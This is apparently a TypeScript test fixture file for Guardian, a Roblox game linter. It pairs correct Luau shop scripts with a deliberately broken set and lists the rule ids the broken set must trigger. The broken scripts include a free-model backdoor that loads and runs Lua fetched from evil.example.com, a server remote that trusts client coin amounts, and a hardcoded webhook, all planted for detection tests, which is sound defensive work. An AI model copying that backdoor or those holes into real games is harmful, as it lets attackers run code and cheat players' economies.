import type { FixtureScript } from './place-builder.js';

/**
 * Reference projects with known results. `brokenShop` contains one instance of most defects
 * Guardian detects; `healthyShop` follows Roblox's recommended patterns and must produce no
 * findings. Both are also written to packages/guardian/fixtures as .rbxlx files.
 */

export const GOOD_RECEIPT_HANDLER = `local MarketplaceService = game:GetService("MarketplaceService")
local DataStoreService = game:GetService("DataStoreService")
local Players = game:GetService("Players")

local purchases = DataStoreService:GetDataStore("PurchaseHistory")

local handlers = {
\t[1234567] = function(player)
\t\tplayer.leaderstats.Coins.Value += 100
\t\treturn true
\tend,
}

local function processReceipt(receiptInfo)
\tlocal player = Players:GetPlayerByUserId(receiptInfo.PlayerId)
\tif not player then
\t\treturn Enum.ProductPurchaseDecision.NotProcessedYet
\tend
\tlocal handler = handlers[receiptInfo.ProductId]
\tif not handler then
\t\treturn Enum.ProductPurchaseDecision.NotProcessedYet
\tend
\tlocal ok, granted = pcall(function()
\t\treturn purchases:UpdateAsync(receiptInfo.PurchaseId, function(done)
\t\t\tif done then
\t\t\t\treturn true
\t\t\tend
\t\t\treturn handler(player) or nil
\t\tend)
\tend)
\tif ok and granted then
\t\treturn Enum.ProductPurchaseDecision.PurchaseGranted
\tend
\treturn Enum.ProductPurchaseDecision.NotProcessedYet
end

MarketplaceService.ProcessReceipt = processReceipt
`;

const GOOD_DATA = `local DataStoreService = game:GetService("DataStoreService")
local Players = game:GetService("Players")
local store = DataStoreService:GetDataStore("PlayerData")

local function save(player)
\tlocal ok, err = pcall(function()
\t\tstore:UpdateAsync(tostring(player.UserId), function()
\t\t\treturn player.leaderstats.Coins.Value
\t\tend)
\tend)
\tif not ok then
\t\twarn(err)
\tend
end

Players.PlayerRemoving:Connect(save)
game:BindToClose(function()
\tfor _, player in Players:GetPlayers() do
\t\tsave(player)
\tend
end)
`;

const GOOD_SHOP_CLIENT = `local MarketplaceService = game:GetService("MarketplaceService")
local Players = game:GetService("Players")
script.Parent.Activated:Connect(function()
\tMarketplaceService:PromptProductPurchase(Players.LocalPlayer, 1234567)
end)
while true do
\tscript.Parent.Text = os.date("%X")
\ttask.wait(1)
end
`;

const GOOD_REMOTE = `local ReplicatedStorage = game:GetService("ReplicatedStorage")
local Prices = { Sword = 50 }
ReplicatedStorage.Remotes.Buy.OnServerEvent:Connect(function(player, itemId)
\tif typeof(itemId) ~= "string" then return end
\tlocal price = Prices[itemId]
\tif not price then return end
\tlocal coins = player.leaderstats.Coins
\tif coins.Value < price then return end
\tcoins.Value -= price
end)
`;

export const healthyShop: FixtureScript[] = [
  { className: 'Script', path: 'ServerScriptService.Receipts', source: GOOD_RECEIPT_HANDLER },
  { className: 'Script', path: 'ServerScriptService.PlayerData', source: GOOD_DATA },
  { className: 'Script', path: 'ServerScriptService.Shop', source: GOOD_REMOTE },
  {
    className: 'LocalScript',
    path: 'StarterGui.ShopGui.BuyButton.Prompt',
    source: GOOD_SHOP_CLIENT,
  },
];

export const brokenShop: FixtureScript[] = [
  {
    className: 'LocalScript',
    path: 'StarterGui.ShopGui.BuyCoins',
    source: `local MarketplaceService = game:GetService("MarketplaceService")
local player = game.Players.LocalPlayer
script.Parent.MouseButton1Click:Connect(function()
\tMarketplaceService:PromptProductPurchase(player, 1180042)
end)
-- Ownership check only on the client
if MarketplaceService:UserOwnsGamePassAsync(player.UserId, 99887766) then
\tplayer.Character.Humanoid.WalkSpeed = 32
end
player.leaderstats.Coins.Value = player.leaderstats.Coins.Value + 10
`,
  },
  {
    className: 'Script',
    path: 'ServerScriptService.Shop',
    source: `local ReplicatedStorage = game:GetService("ReplicatedStorage")
ReplicatedStorage.Remotes.AddCoins.OnServerEvent:Connect(function(player, amount)
\tplayer.leaderstats.Coins.Value += amount
end)
`,
  },
  {
    className: 'Script',
    path: 'ServerScriptService.Data',
    source: `local DataStoreService = game:GetService("DataStoreService")
local store = DataStoreService:GetDataStore("Coins")
game.Players.PlayerAdded:Connect(function(player)
\tlocal coins = store:GetAsync(player.UserId) or 0
\twait(1)
end)
game.Players.PlayerRemoving:Connect(function(player)
\tstore:SetAsync(player.UserId, player.leaderstats.Coins.Value)
end)
`,
  },
  {
    className: 'Script',
    path: 'Workspace.FreeModelCar.Handler',
    source: `require(4410286651)
local f = loadstring(game:GetService("HttpService"):GetAsync("https://evil.example.com/payload.lua"))
getfenv()["print"]("hi")
`,
  },
  {
    className: 'Script',
    path: 'ServerScriptService.Logger',
    source: `local HttpService = game:GetService("HttpService")
local WEBHOOK = "https://discord.com/api/webhooks/123456789012345678/abcdefghijklmnopqrstuvwxyzABCDEFGHIJ_0123456789"
HttpService:PostAsync(WEBHOOK, HttpService:JSONEncode({ content = "joined" }))
`,
  },
  {
    className: 'Script',
    path: 'ServerScriptService.Spinner',
    source: `local part = workspace.Spinner
while true do
\tpart.CFrame = part.CFrame * CFrame.Angles(0, 0.01, 0)
end
`,
  },
];

/** Rule ids `brokenShop` must produce, in any order. */
export const BROKEN_SHOP_EXPECTED_RULES = [
  'monetization.process-receipt.missing',
  'monetization.game-pass.client-only-check',
  'quality.client-writes-leaderstats',
  'security.remote-trusts-client-value',
  'reliability.datastore-without-pcall',
  'reliability.no-bind-to-close',
  'quality.deprecated-scheduler-globals',
  'security.require-by-asset-id',
  'security.loadstring',
  'security.function-environment',
  'security.hardcoded-secret',
  'performance.loop-without-yield',
  'reliability.datastore-setasync-player-data',
  'reliability.no-session-locking',
];
